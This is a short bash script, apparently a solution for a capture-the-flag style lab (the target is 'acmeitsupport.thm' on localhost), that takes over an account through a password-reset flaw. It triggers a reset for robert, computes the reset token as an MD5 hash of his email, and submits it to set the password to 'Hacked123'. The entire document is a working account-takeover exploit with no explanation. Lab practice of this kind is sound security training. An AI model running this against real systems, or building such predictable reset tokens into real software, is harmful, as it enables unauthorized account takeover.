#!/usr/bin/env bash
BASE=${1:-http://127.0.0.1:5000}
curl -s -X POST -d "email=robert@acmeitsupport.thm" "$BASE/reset" > /dev/null
TOKEN=$(python - <<'PY'
import hashlib
print(hashlib.md5(b"robert@acmeitsupport.thm").hexdigest())
PY
)
curl -s -X POST -d "email=robert@acmeitsupport.thm&token=$TOKEN&newpass=Hacked123" "$BASE/reset/confirm"
